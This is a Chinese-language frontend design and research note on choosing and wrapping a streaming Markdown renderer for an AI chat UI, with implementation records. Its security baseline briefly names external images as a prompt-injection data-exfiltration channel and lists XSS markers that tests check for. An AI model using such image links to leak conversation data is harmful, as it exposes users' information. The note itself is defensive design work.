| `marked` / `markdown-it` | marked 18.4.3（MIT） | 纯解析器（输出 HTML 字符串/Token） | 无 | 无 | 需要自己写 React 映射与 sanitize；XMarkdown 已基于 marked 封装，没必要直接用 |
| **Markstream**（`markstream-react` 等） | 2.0.41（2026-12-21），多框架家族 | 面向流式的 Markdown 渲染器家族（Vue/React/Solid/Svelte/Angular…） | 虚拟窗口 + 增量批处理、渐进式 Mermaid、流式代码块、safe HTML policy、SSR | Mermaid、KaTeX、D2、Infographic、增强代码块 | 活跃但生态比前两者小；可作备选观察 |
| **AI Elements**（Vercel） | 迁移到 shadcn/ui；旧站 2026-11 底弃用 | 聊天界面组件目录（Message / Response→Streamdown / Reasoning / Tool / Inline Citation / Sources / Code Block / Task / Plan / Confirmation / Queue…） | 跟随 Streamdown | 跟随其插件 | 不直接依赖（Tailwind/shadcn）；**信息架构参考价值高**：消息、响应、推理、工具、引用、来源、操作条怎么拆 |
| 终端参考 | glamour / chroma（opencode 旧 TUI）、lipgloss 等 | 终端渲染 | — | — | 仅作 opencode 背景，不适用于 Web |

### 5.2 重点对比：XMarkdown vs Streamdown

| 维度 | `@ant-design/x-markdown` 2.10.0 | Streamdown 2.8.3 |
| --- | --- | --- |
| 解析基础 | `marked`（CommonMark/GFM） | remark/rehype 管线（`react-markdown` 直替）+ `remend` 字符串预处理 |
| 未完成语法 | `incompleteMarkdown: 'placeholder' \| 'complete'`；类型：`link`、`image`、`heading`、`table`、`xml`；可给未完成类型映射占位组件（如 `table-loading`） | `remend` 八类处理器 + 自定义处理器与上下文工具；占位 `streamdown:incomplete-link/image`；`pendingInlineMarkers`；文档逐项列出支持的模式 |
| 性能结构 | `incremental` 在 column-0 `#` 标题处切段（围栏内、HTML 块、`$$` 内的 `#` 不算；出现链接引用/脚注定义或自定义标签跨段时停用）；`keepSectionsOnEnd` 默认 true 保留段、不重挂组件；自定义组件用 `arePropsEqualIgnoringDomNode` memo | 用 `marked` Lexer 切块、每块 `React.memo`、索引 key、`startTransition`、处理器 LRU（100）；自定义比较器 |
| 代码块 | 映射到 `@ant-design/x` 的 `CodeHighlighter`（`react-syntax-highlighter` 的 PrismLight 模式，按 `lang` 自动按需加载语言；`header`、`highlightProps`、`styles`/`classNames`） | `@streamdown/code`：Shiki 双主题、200+ 语言、行号/起始行、raw 语言、复制/下载、限高 + 流式贴底、加载时先出纯文本壳再上色 |
| 数学 | `@ant-design/x-markdown/plugins/Latex`（KaTeX；`replaceAlignStart` 默认 true；`katexOptions` 默认 `{ output: 'mathml' }`） | `@streamdown/math` |
| Mermaid | 映射到 `@ant-design/x` 的 `Mermaid`（`actions.enableZoom/enableDownload/enableCopy/customActions`、`config`、`onRenderTypeChange('code'\|'image')`、`highlightProps`）；流式门控需自行按 `streamStatus`/闭合判断 | `@streamdown/mermaid`（全屏/下载/复制/缩放、错误组件带 `retry`、默认 strict + `suppressErrorRendering`）；官方给出 `useIsCodeFenceIncomplete` 门控示例 |
| CJK 中文加粗 | issue #2038 → PR #2102（2026-12-11 合入 main，默认开启 `marked-cjk-friendly`，`cjkFriendly={false}` 可关）**尚未进 2.10.0 发布版**；当前可用 `config` 传自定义 marked 扩展（维护者建议） | `@streamdown/cjk` 插件现成：`remark-cjk-friendly` + 删除线 + autolink 边界 + `singleTilde` 选项 |
| 安全 | 宣称默认安全、不使用 `dangerouslySetInnerHTML`，用 DOMPurify；有 `escapeRawHtml` 选项；具体外链/图片策略需实测并在包装层补 | 文档最完整：`rehype-sanitize`（GitHub schema + tel）+ `rehype-harden`（链接/图片域名前缀、协议、`defaultOrigin`、`allowDataImages`）、`linkSafety` 确认弹窗、`allowedTags`、`skipHtml`、`streamdown/core` 不带 `rehype-raw`；明确提示「外链图片是提示注入外带通道」 |
| 样式体系 | Ant Design 体系（CSS 类名 + CSS 变量）；与现有白蓝主题同一套 token 思路，需要自己写 `packages/ui` 下的 markdown 样式 | 强依赖 Tailwind CSS；无 Tailwind 无法正确显示 |
| 配套组件 | `@ant-design/x` 2.10.0 已含：`CodeHighlighter`、`Mermaid`、`Think`、`Sources`、`Actions`（消息操作条，支持 `items`/`onClick`/`fadeIn`）、`Bubble.contentRender` / `streaming`、`ThoughtChain` | AI Elements 组件目录（但基于 shadcn/Tailwind） |
| 维护与版本 | 与 `@ant-design/x` 同版本号同步发版（2.10.0 同一天），2026-12-11 仍在合 PR，维护活跃 | 发版很活跃（2.8.0→2.8.3 一个月内三次），Vercel 背景 |
| 体积 | 解包 6.2 MB（含 katex）；`@ant-design/x` 的 mermaid/react-syntax-highlighter 已在依赖树；需按需/懒加载 + 过 480 KB 预算 | 核心 151 KB 解包，Shiki/mermaid 另计；Tailwind 还需构建链变更 |

> 补充：Ant Design X 文档示例里 `components` 对象若内联写函数组件，每次渲染都是新组件类型，会重建子树；官方要求「组件引用稳定，额外数据走 `componentsProps`」。这条在流式场景下是硬约束。

### 5.3 结论

1. **主方案：`@ant-design/x-markdown`（与 `@ant-design/x` 同 2.10.x 锁版本）**。理由：不引第二套样式体系、`Bubble` 直接可插、代码高亮/Mermaid/Sources/Think/Actions 已在已装依赖里、文档已覆盖最麻烦的流式不完整类型与增量分段。已知缺口三个，在 `@plugento/ui` 包装层补齐：
   - 中文加粗：等 `#2102` 发版，期间给 `config` 加 CJK marked 扩展（或 `cjkFriendly` 选项出现后打开）；
   - Mermaid/公式重块：用 `streamStatus`/「围栏是否闭合」做门控 + 懒加载 + 错误回退源码；
   - 安全策略：按 §3.5 明确 raw HTML/链接/图片策略并写测试。
2. **Streamdown 作为能力基准与 Plan B**：它的 remend 处理器表、`useIsCodeFenceIncomplete`、`rehype-harden` 图片/链接限制、CJK 插件、代码块限高贴底/复制禁用等都可作为验收清单；若最终要改用 Streamdown，必须新增 ADR 说明 Tailwind 样式隔离方案及与 ADR-0003/前端收敛规则的取舍。
3. **不推荐自研**：`remend` 级别的字符串级修复 + 分块 memo + 组件缓存稳定性 + 安全策略是大量踩坑堆出来的；除非 XMarkdown 出现阻塞缺陷，否则不要自己维护 `react-markdown` 管线。
4. **AI Elements / opencode 是信息架构参考**：消息 = parts（文本/思考/工具/引用/产物）+ 操作条（复制、重新生成、反馈）；Ant Design X 的 `Actions`、`Think`、`Sources` 可对应落地。

---

## 6. Plugento 落地设计草案

### 6.1 位置与边界

- 在 `frontend/packages/ui` 新增受控导出的 Markdown 能力（名字待定，如 `Markdown` 或 `MarkdownContent`）：
  - 依赖：`@ant-design/x-markdown`（与 `@ant-design/x` 同版本）；`MarkdownMermaid`/公式等重块用动态 `import()` 懒加载（`React.lazy` + Suspense 占位）。
  - 包装层放 `packages/ui/src/markdown/`：组件映射（代码块、表格、链接、图片、Mermaid）、安全策略、流式参数、样式（`packages/ui/styles/` 或组件自带 CSS），并纳入 `bundle:check` 校验。
  - 业务侧（`apps/web`）只从 `@plugento/ui` 导入，满足 `ArchitectureGuardTest` 与 AGENTS 约定。
- `@plugento/ui` 的受控导出清单同步补充用到的 `@ant-design/x` 组件（`CodeHighlighter`、`Mermaid`、`Think`、`Sources`、`Actions`）。

### 6.2 组件拆分（信息架构）

```
AssistantMessage (Bubble 外框，保留白蓝气泡/头像/状态)
├── MessageBody           ← 同一个组件用于流式气泡与历史消息
│   └── MarkdownContent   ← XMarkdown 包装：streaming / components 映射 / 安全配置
├── CitationsBar          ← 现有引用标签（P2 可升级为正文角标 [n] + Sources）
├── MessageActions        ← 复制整条（Actions）；P2：重新生成/反馈
└── ErrorAlert
(运行态独立块，按发生顺序放在消息流里)
├── ToolChain (ThoughtChain) / ConfirmationCard / Artifacts
└── P2：ReasoningBlock（Think）、工具卡片按 part 顺序交错
```

`MessageList` 改动要点：

- 历史消息：`<Bubble contentRender={() => <MessageBody content={message.content} streaming={false} />} />`（或不用 `contentRender`，直接把 `MessageBody` 作为 Bubble 的 `content` 节点）。
- 流式气泡：`<Bubble streaming content={<MessageBody content={streamingText} streaming />} />` —— **与历史消息同一组件**，避免 `message.done`/重新拉取时的样式跳变。
- 流式结束：`message.done` 记下全文；SSE 结束拿到 `detail.messages` 后，在一次状态更新里同时替换消息并清空 `streamingText`（避免一帧空白或双气泡）；SSE 异常/中止时切 `streaming=false` 落终态（显示已收到内容 + 中止提示）。
- 自动滚动：跟随逻辑改为「仅当用户贴底（距底 < 48px）才跟随」，流式跟随用即时滚动（或 rAF 节流），新增「回到底部」按钮；用户上滚即停止跟随。
- `ThoughtChain`/确认卡/产物/引用展示保持现状，只做排版收口（P1 再考虑 part 顺序）。

`MarkdownContent` 的 `components` 映射建议：

| 标签 | 渲染 |
| --- | --- |
| `code`（`block` 且带 `lang`） | `CodeBlock`：`CodeHighlighter`（PrismLight 按需语言）+ 头部（语言名 + 复制按钮；`streamStatus === 'loading'` 时禁用复制）；限高（如 `max-height: 360px; overflow: auto`），流式期自动贴底、用户上滚即取消；`raw` 语言（`ascii/diagram/text` 等）关高亮；`diff/patch` 预留增删样式（P1） |
| `code`（行内） | 浅灰底、等宽、圆角内边距（样式在 `packages/ui`） |
| `mermaid`（或 `code` 且 `lang === 'mermaid'`） | 懒加载 `Mermaid`；`streamStatus === 'loading'` 时显示代码块/骨架占位，**闭合后**才渲染图；`config` 对齐白蓝主题；`securityLevel: 'strict'`；失败回退显示源码 + 重试；`actions: { enableZoom, enableDownload, enableCopy }` |
| `table` | 外包可横滚容器（`overflow-x: auto`），白蓝边框、表头浅灰底；限高可选 |
| `a` | `http/https/mailto` 放行；外链 `target="_blank" rel="noopener noreferrer"`；站内 `/` 链接同窗；未完成链接（占位）不可点 |
| `img` | 默认只允许同源/`blob:`（或产品确定的白名单/代理）；否则显示占位说明；`loading="lazy"` |
| `think` / `sources` | 可映射到 `@ant-design/x` 的 `Think` / `Sources`（P2） |

### 6.3 流式状态机

```text
          createRun / SSE message.delta
idle ─────────────────────────────────▶ streaming(text)
                                           │
        message.done / run.finished ──▶ finishing(text = message.done 全文)
                                           │ SSE 结束 + 会话详情已回填
                                           ▼
                                         done（历史消息，streaming=false）
        error / abort ─────────────────▶ stopped（streaming=false，保留已收文本 + 提示）
```

- 显示层修复只用于渲染，不改存储文本；`streaming=false` 时按原文渲染（占位符全部落定，XMarkdown `hasNextChunk: false`）。
- `streaming` 布尔预设会自动打开 `incremental` + `incompleteMarkdown: 'complete'` + `typewriter`；若觉得打字机效果太慢/抖动可传对象只保留 `hasNextChunk` + `incremental` + `incompleteMarkdown`（白蓝企业风建议默认关闭打字机，保留尾光标/轻淡入，并尊重 `prefers-reduced-motion`）。

### 6.4 消息 parts 模型（P2，需后端/协议配合）

- 目标：像 opencode 一样按 part 存与渲染，历史回放能看到工具调用与思考。
- 现状缺口：`MessageView` 只有 `content`；`tool.*` 事件不落库/不回放；无 reasoning 事件。
- 草案（需改 `spec/api/api.md` 与 `data-model`，另起专题/ADR）：
  - `MessageView` 增加 `parts[]`（`text | reasoning | tool | citation`），或独立 `run_steps` 持久化并按 `messageId` 查询；
  - SSE 增加 `reasoning.delta / reasoning.done`（若模型的推理链可拿到）；`tool.*` 已具备；
  - 前端 `AssistantMessage` 按 parts 顺序渲染：`ReasoningBlock`（折叠 + 耗时）、`ToolCard`、文本段落、引用角标 `[n]` → 现有引用抽屉。
- 在 P2 之前，前端可以先定义本地 `parts` 结构（流式期由事件拼出），P0/P1 只渲染文本部分，不阻塞先行体验改造。

### 6.5 白蓝排版（样式收口到 `packages/ui`）

- 正文 14px / 行高 1.7（中文 1.75 亦可），段落间距 8–10px；标题 `h1–h3` 收敛到气泡字号（如 18/16/15，字重 600），不使用文档站的超大标题。
- 行内代码：`#f1f5f9` 底、`#0f172a` 字、`border-radius: 6px`；代码块：白底 + `#e2e8f0` 边框（不用深色主题，贴合白蓝企业风），头部 `#f8fafc`，等宽字体 `ui-monospace, SFMono-Regular, Consolas, monospace`。
- 表格：头部 `#f8fafc`、边框 `#eef2f7`、单元格 `padding: 8px 10px`；外框圆角 8px。
- 引用块：左侧 3px `#2563eb` 竖线 + `#f8fafc` 底；列表缩进与项目符号色 `#64748b`。
- 链接 `#2563eb`，hover 下划线；分隔线 `#eef2f7`。
- 代码/表格/图片宽度不撑破气泡：气泡最大宽度与 `min-width: 0`；长 URL 断行（`overflow-wrap: anywhere`）。
- 动效：淡入 150–200 ms、尾光标 `▋`（或 CSS 光标）在 `prefers-reduced-motion: reduce` 下关闭。

### 6.6 安全基线（写进包装组件默认值 + 测试）

- Markdown 内容全部视为不可信：默认转义 raw HTML（除非产品明确需要 `escapeRawHtml: false` 对应的允许标签）；所有自定义组件不拼 HTML 字符串。
- 链接协议白名单；外链新窗 + `noopener noreferrer`。
- 图片：默认只允许同源与 `blob:`（本地上传/产物），外链图片显示占位或需用户点击加载（防止提示注入外带）；`data:` 大图禁止。
- Mermaid：`securityLevel: 'strict'`、`suppressErrorRendering` 一类防半截渲染；不执行围栏里的可点击指令到站外。
- 公式：KaTeX 只渲染（`trust` 不放开 `\href` 等危险命令）。
- 测试语料见 §3.5，断言 DOM 中不出现 `script/iframe/onerror/javascript:`。

### 6.7 性能与体积

- 性能：XMarkdown `incremental` + 组件引用常量/`useMemo` + `arePropsEqualIgnoringDomNode`；如流式仍卡，SSE `message.delta` 先缓冲，按 rAF/40–60 ms 批量 `setStreamingText`。
- 懒加载：Mermaid（包大）、KaTeX 插件按需 `import()`；`CodeHighlighter` 默认 PrismLight 按需语言；消息列表在会话很长时再考虑虚拟化（P2）。
- 体积：落地后跑 `cd frontend && pnpm -r build && node scripts/check-bundle-budget.mjs`，工作台 gzip 合计须 ≤ 480 KB；超标时把 Markdown 包装组件或重块拆成异步 chunk（Vite 动态 import 自动分包），或经拍板调整预算。
- 渲染次数观测：开发期可给 `MarkdownContent` 加轻量计数（或 React DevTools Profiler）确认每个 delta 只重渲染尾段。

### 6.8 测试与验收语料

- 单元/组件（vitest + Testing Library，`packages/ui/src/**/*.test.tsx`）：
  - 典型文档语料：标题/列表/嵌套列表/引用/表格/行内与块级代码/链接/图片/公式/Mermaid/HTML 片段/中文标点强调。
  - **流式切片用例**：把同一份语料按不同步长（每 1/3/7 字符）切块，逐块更新 `streaming` 渲染，断言不抛错、无裸 HTML 注入、最终（`streaming=false`）输出与一次性渲染一致（可对比 `container.innerHTML` 的关键结构或快照）。
  - 关键边界：半截围栏、半截加粗、半截链接、半截表格、`20~25°C`、`**中文（括注）。**后文`（发版前预期不粗，发版后转绿）、`$5 和 $10`、`x = 2 ** 3` 在代码块内、`align*`、未闭合 `$$`、Mermaid 闭合前不渲染。
  - 安全语料（§3.5）。
  - `streaming` 结束落终态（XMarkdown `hasNextChunk: false`）后占位组件消失。
- 视觉/交互（ego-browser 或 Playwright，针对开发环境）：长文流式滚动是否跟随/上滚即停、回到底部按钮、代码复制禁用与恢复、Mermaid 渲染与失败回退、宽表横滚、移动端宽度（工作台窄屏）下气泡不溢出。
- 构建校验：`pnpm -r typecheck`、`pnpm -r build`、`pnpm test`、`node scripts/check-bundle-budget.mjs`、后端 `ArchitectureGuardTest` 相关的 `./scripts/test-db.sh mvn -B -pl plugento-app -am test`（改动涉及 guard 时）。

### 6.9 分阶段计划（建议）

| 阶段 | 范围 | 交付/验收 |
| --- | --- | --- |
| **P0 流式 Markdown 基础**（纯前端，rc.2 内可排） | `@plugento/ui` 新增 `MarkdownContent`（XMarkdown 2.10.x：`streaming`、`incremental`、`components` 的 code/table/a/img/HTML 转义；`CodeHighlighter` 代码块 + 复制（流式中禁用）+ 限高滚动）；白蓝排版样式；`MessageList` 历史消息与流式气泡统一接入；自动滚动改为贴底跟随 + 回到底部；安全默认值与测试语料；体积预算校验 | 工作台模型输出的标题/列表/表格/代码/链接正常渲染；流式过程无明显原始标记闪烁；流式与历史消息外观一致；单测/构建/体积检查通过；`spec/frontend/ux.md` §4 同步 |
| **P1 富内容与细节** | `Latex` 插件；`Mermaid` 懒加载 + 围栏闭合门控 + 错误回退源码 + 对齐主题；表格横向滚动/限高；图片策略落地；CJK 修复（等 #2102 发版或 `config` 扩展）；动效（淡入/尾光标，尊重 reduced-motion）；消息级复制（`Actions`）；代码块流式贴底/上滚取消；长表/长代码块视觉回归 | 公式与图表只在完整时出现、失败可读源码；中文加粗语料通过；`prefers-reduced-motion` 生效；浏览器自测通过 |
| **P2 结构化输出与长会话** | 后端/SSE：reasoning 事件、工具步骤与消息 parts 持久化（`spec/api/api.md`、`data-model`、ADR）；前端按 part 渲染（Think/ReasoningBlock、工具卡交错、行内引用 `[n]` → Sources/引用抽屉）；消息操作条（复制/重新生成/反馈）；长会话虚拟化与滚动锚定；查看原文（conceal 对应物）、页内查找 | 历史回放能看到思考/工具/引用；长会话流式不卡顿；协议与规格同步 |

---

## 7. 待拍板

1. **组件选型**：确认 `@ant-design/x-markdown`（推荐）还是 Streamdown；后者需 ADR 处理 Tailwind 样式隔离与前端样式收敛规则。
2. **重块首版范围**：公式、Mermaid 是否 P1 就上（建议上，但懒加载 + 闭合门控）；是否有需要「图表/生成式 UI」的后续方向（另题）。
3. **图片策略**：默认禁止外链图片（推荐）、白名单还是后端代理？
4. **流式动效**：打字机/淡入/尾光标的默认开关（建议默认轻动效、可关、跟随 reduced-motion）。
5. **后端排期**：reasoning / tool parts 的持久化是否进 P2 排期（影响「历史回放」与「工具卡交错」）。
6. **体积预算**：若引入 XMarkdown + Latex 后工作台 gzip 超 480 KB，是拆分懒加载 chunk 还是调整预算（需改 `check-bundle-budget.mjs`）。
7. **文档沉淀**：本调研在 `.agent/topics/`；实施时把最终交互/样式决定同步进 `spec/frontend/ux.md`，把「选 XMarkdown 而非 Streamdown / 样式收口」写为 ADR（编号顺延，需先看 `spec/adr/README.md`）。

---

## 8. 参考

**Paideia 代码与规格**
- `frontend/apps/web/src/features/chat/MessageList.tsx`、`useChatSession.ts`、`chat.css`
- `frontend/packages/ui/src/index.tsx`、`theme.tsx`；`frontend/packages/core/src/types.ts`
- `frontend/scripts/check-bundle-budget.mjs`；`backend/plugento-app/src/test/java/io/github/xiaou61/plugento/ArchitectureGuardTest.java`
- `spec/frontend/ux.md` §4；`spec/api/api.md`（Run SSE）；`spec/adr/ADR-0003-clean-white-blue-enterprise-ui.md`

**opencode（`anomalyco/opencode`，`dev` 分支，2026-12-22 读取）**
- `packages/cli-rs/crates/ui/src/markdown.rs`、`packages/cli-rs/crates/tui/src/routes/session/messages/{assistant,reasoning,list}.rs`、`packages/cli-rs/crates/ui/src/{code,diff}.rs`
- `packages/cli-rs/parity/deviations/{OT2049-markdown-engine,V03-markdown-widget,H06-streaming-highlight,H06-chunked-diff-highlights,H06-highlight-queries,F16-plugin-renderer-claims}.md`
- `packages/cli-rs/parity/scenarios/OT/held-fence.sim.ts`、`packages/cli-rs/parity/component/U.4a-markdown.tsx`、`packages/cli-rs/parity/fixtures/U.4a/*`
- `packages/desktop/apps/desktop/src/plugin_host/ui/nodes/markdown.rs`、`.../ui/surfaces/code_blocks.rs`；`packages/desktop/README.md`；`packages/cli-rs/README.md`
- Issue #2956「Evaluate migrating Go-based TUI to Ink」（2025-10-03，记录旧 Go TUI 的 glamour/chroma 栈）

**Ant Design X**
- `@ant-design/x-markdown` 文档：https://x.ant.design/x-markdowns/introduce/ 、`.../streaming/`、`.../components/`、`.../chat-enhancement/`、`.../data-display/`、`.../rich-text/`、`.../plugins/`、`.../plugin-latex/`
- Issue #2038「markdown加粗渲染问题」与 PR #2102（2026-12-11 合入，CJK 友好强调，`cjkFriendly`）：https://github.com/ant-design/x/issues/2038
- npm：`@ant-design/x-markdown@2.10.0`、`@ant-design/x@2.10.0`（均 2026-10-29 发布）

**Streamdown / remend**
- 文档：https://streamdown.ai/docs 、`/docs/getting-started`、`/docs/termination`、`/docs/memoization`、`/docs/security`、`/docs/code-blocks`、`/docs/plugins/{code,mermaid,cjk}`
- npm：`streamdown@2.8.3`（2026-12-14）、`remend@1.5.2`
- 解读文章：Tiger Abrodi, *How To Build a Performant AI Markdown Renderer*（2026-03-29，拆解 Streamdown 的修复/分块/startTransition/安全）

**其他**
- AI Elements：https://elements.ai-sdk.dev/components/message （组件目录与 Message/Response 拆分）
- Markstream：https://github.com/Simon-He95/markstream-vue （多框架流式 Markdown，2.0.41 / 2026-12-21）
- OpenTUI：https://github.com/anomalyco/opentui （opencode TUI 的终端 UI 内核，Zig 原生核心 + TS/Rust 绑定）

---

## 9. 落地记录（2026-12-22，P0 + P1）

已实现（详见 ADR-0029、`spec/frontend/ux.md`）：

- `packages/ui/src/MarkdownContent.tsx`：`@ant-design/x-markdown@2.10.0` 包装 + 白蓝样式（`packages/ui/styles/base.css` 的 `.plugento-md`）；`SessionTimeline` 的助手消息与实时流式气泡统一改用它；`MessageList` 改为贴底才跟随 + 上滚出现「回到底部」。
- 安全默认值：`escapeRawHtml`、链接协议白名单、外链新窗、外链/`data:` 图片隐藏占位、表格横滚、未知语言/超长代码块回退纯文本。
- 测试：`packages/ui/src/MarkdownContent.test.tsx`（基础 Markdown、代码块复制/流式禁用、流式半截加粗、HTML/链接/图片防护）。

与原方案的偏差：

- **未用 `@ant-design/x` 的 `CodeHighlighter`**：其动态 import 模板让 Vite 打出约 300 个 Prism 语言 chunk，实测工作台 gzip 1000.7 KB / 管理端 1358.1 KB（预算 469/928 KB）；改为 `refractor` 按需注册常用语言（25 种）后工作台 434.8 KB、管理端 788.0 KB。
- **未开 `typewriter` / `tail`**：流式对象只保留 `hasNextChunk` + `incremental` + `incompleteMarkdown: 'complete'`，避免打字机延迟，白蓝企业风保持克制。
- **CJK 加粗暂未修**：`#2102`（`marked-cjk-friendly`，`cjkFriendly`）已合入 main 但未进 2.10.0；升级后开启，或期间用 `config` 传 marked 扩展。
- 体积余量：工作台 434.8/469 KB（约 34 KB）。P1 的 KaTeX、Mermaid 必须懒加载；若总 gzip 超预算需按 §7 第 6 条拍板。

### P1 补充（同日）

- **CJK 强调**：`marked-cjk-friendly@0.1.4` + 移植 ant-design/x#2102 的 tokenizer 包装（`markdownCjkExtension.ts`），`**中文（括注）。**后文` 正常加粗、纯英文不变；等 XMarkdown 发版内置 `cjkFriendly` 后可移除。
- **公式（KaTeX）**：内容可能含数学（`$`/`\(`/`\[`）时动态 `import('@ant-design/x-markdown/plugins/Latex')`；`$5 到 $10` 按插件规则不误判；懒加载 chunk 约 76 KB gz。
- **Mermaid**：围栏闭合（`streamStatus=done`）后才动态 `import('./renderMermaid')`（`mermaid@11.17.2`，`securityLevel: 'strict'`、白蓝主题变量）；流式期只显示代码，失败回退源码并提示「图表渲染失败，显示源码」；相关懒加载 chunk 合计约 0.9 MB gz，仅在出现图表时下载。
- **动效**：流式期开启文本淡入（160ms ease-out）与尾光标 `▋`；`prefers-reduced-motion` 下关闭动画；仍未开 `typewriter`。
- **代码块/表格**：流式期 `pre` 贴底跟随、上滚取消；表格限高 360px + 表头吸顶。
- **消息级复制**：助手消息悬停操作新增「复制」（复制原始 Markdown）。
- **导出与体积预算**：`MarkdownContent` 改从 `@plugento/ui/markdown` 子路径导出（`@plugento/ui` 入口重导出会让管理端打入 Mermaid/KaTeX 懒加载 chunk，管理端合计一度 1741 KB）；`check-bundle-budget.mjs` 改为「首屏（`index.html` 入口 + modulepreload）/ 单 chunk / 含懒加载合计」三项：工作台 439.2/480 KB 首屏、1369.0/1600 KB 合计；管理端 752.9/950 KB 合计（首屏 272.1 KB）。

### P2 补充（同日）

- **行内引用 `[n]`**：`markdownCitationExtension.ts` 把 `[n]`（不干扰 `[n](链接)`/引用链接/代码）转成 `cite-ref` 标签；`MarkdownContent` 新增 `citationRanks` + `onCitationClick`，命中传入序号才渲染为蓝色角标 `.plugento-md-cite`，未命中/未传保持原文；`SessionTimeline` 把每条助手消息的引用序号与 `onOpenCitation(runId, rank)` 传入（流式期引用尚未回填时保持原文，完成后自动可点），底部引用标签保留。
- **查看原文/查看渲染**：非流式助手消息悬停操作新增切换，原文以 `pre.plugento-msg-source` 显示原始 Markdown。
- **长会话性能**：`MessageList` 的 `timelineItems` 用 `useMemo`（流式增量不重复 `buildTimeline`）；`TimelineView` 拆出 `memo` 化行组件（`UserRow`/`AssistantRow`/`ThoughtRow`/`PlanRow`/`ToolRow`/`NoticeRow`/`BoundaryRow`），回调经 ref 稳定、`common` 稳定，历史行流式时不重渲染；`.plugento-timeline-row` 加 `content-visibility: auto` + `contain-intrinsic-size: auto 56px`。
- **重新生成与反馈（当日补齐）**：后端新增 `POST /api/v1/sessions/{sessionId}/regenerate`（空闲校验、复用最后一条 `USER_MESSAGE`、清理其后事件/消息与旧 Run 反馈、保留附件与 `skill_key`、审计 `run.regenerate`）与 `run_feedback` 表 + `GET/PUT/DELETE /api/v1/runs/{runId}/feedback`（UP/DOWN 幂等覆盖、可清除、审计 `run.feedback` / `run.feedback.clear`、`SessionDetail.feedbackByRun` 回显）；管理端 `GET /api/v1/admin/runs/feedback-summary` + 运行列表「反馈」列 + 运行页顶部统计卡；前端最后一条「有回答的」助手消息「重新生成」（最新一轮无助手回复时挂到最后一条用户消息）与「有帮助 / 没帮助」按钮；rewind / regenerate / 删除会话清理对应反馈；新增 `RegenerateAndFeedbackIntegrationTest` 与 `SessionTimeline` 用例。页内查找仍由浏览器原生查找承担。思考/工具/引用等 part 持久化已由 ADR-0030 的 `session_events` 实现。
